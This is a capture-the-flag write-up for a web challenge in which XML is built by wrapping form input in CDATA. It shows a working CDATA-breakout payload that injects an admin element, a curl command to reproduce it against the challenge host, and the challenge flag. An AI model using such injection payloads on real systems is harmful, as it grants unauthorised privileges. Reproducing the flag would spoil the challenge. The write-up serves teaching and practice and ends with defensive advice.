# XML-kontroll 2

- **Category:** Web
- **Target:** `http://xmlkontroll2.challs.crate.nu/`
- **Hint:** *"Not just a check, but control!"*
- **Flag:** `cratectf{varför_skriver_jag_mitt_lösenord_så_här?}`

## Challenge Description

> Not just a check, but control!

A Swedish cyber-security news portal, **"XML-kontroll 2"**. Its *Inställningar* (Settings) page lets a visitor set a username (*Namn*) and a country (*Land*); the server serialises those values into an XML document, parses it, and renders the result back to you. The tagline is the hint: the parser doesn't merely *validate* your input, it lets you *control* the document that gets built, including fields you were never meant to touch.

**Target:** `http://xmlkontroll2.challs.crate.nu/` (live instance)

## Challenge
A Swedish cyber-news site ("XML-kontroll 2") with a **Settings** page (`/settings`) containing a
`name` + `country` form that POSTs `multipart/form-data`. The action URL carried a `?debug=0`
parameter.

## Recon
Flipping the debug flag to `?debug=1` makes the server echo how it builds and parses the XML.
It wraps the user input into a fixed template **inside `<![CDATA[ ... ]]>`**:

```xml
<?xml version="1.0"?>
<user>
  <isadmin>false</isadmin>
  <name><![CDATA[ <your name> ]]></name>
  <country><![CDATA[ <country> ]]></country>
</user>
```

The CDATA wrapping is meant to neutralise markup — but `]]>` closes a CDATA section, so the
input can **break out** and inject arbitrary XML. The target is the `<isadmin>` element.

## Exploit
Set the `name` field to break out of CDATA and inject a second `isadmin`:

```
]]></name><isadmin>true</isadmin><name><![CDATA[
```

Resulting parsed document (two `<isadmin>` nodes, the injected one last):

```xml
<user>
  <isadmin>false</isadmin>
  <name></name><isadmin>true</isadmin><name></name>
  <country>se</country>
</user>
```

The application reads the **last** `isadmin` element, so it now sees `true` → admin view, which
renders an unpublished draft article containing the flag (the CEO's leaked password).

### Reproduce
```bash
curl -s "http://xmlkontroll2.challs.crate.nu/settings?debug=0" \
  -F 'name=]]></name><isadmin>true</isadmin><name><![CDATA[' \
  -F 'country=se'
```

## Flag
```
cratectf{varför_skriver_jag_mitt_lösenord_så_här?}
```

## Lesson
CDATA is **not** a sanitiser — `]]>` escapes it. Never build XML by string-concatenating
untrusted input; use a real XML builder, and don't trust a privilege flag that lives in the same
client-influenced document.
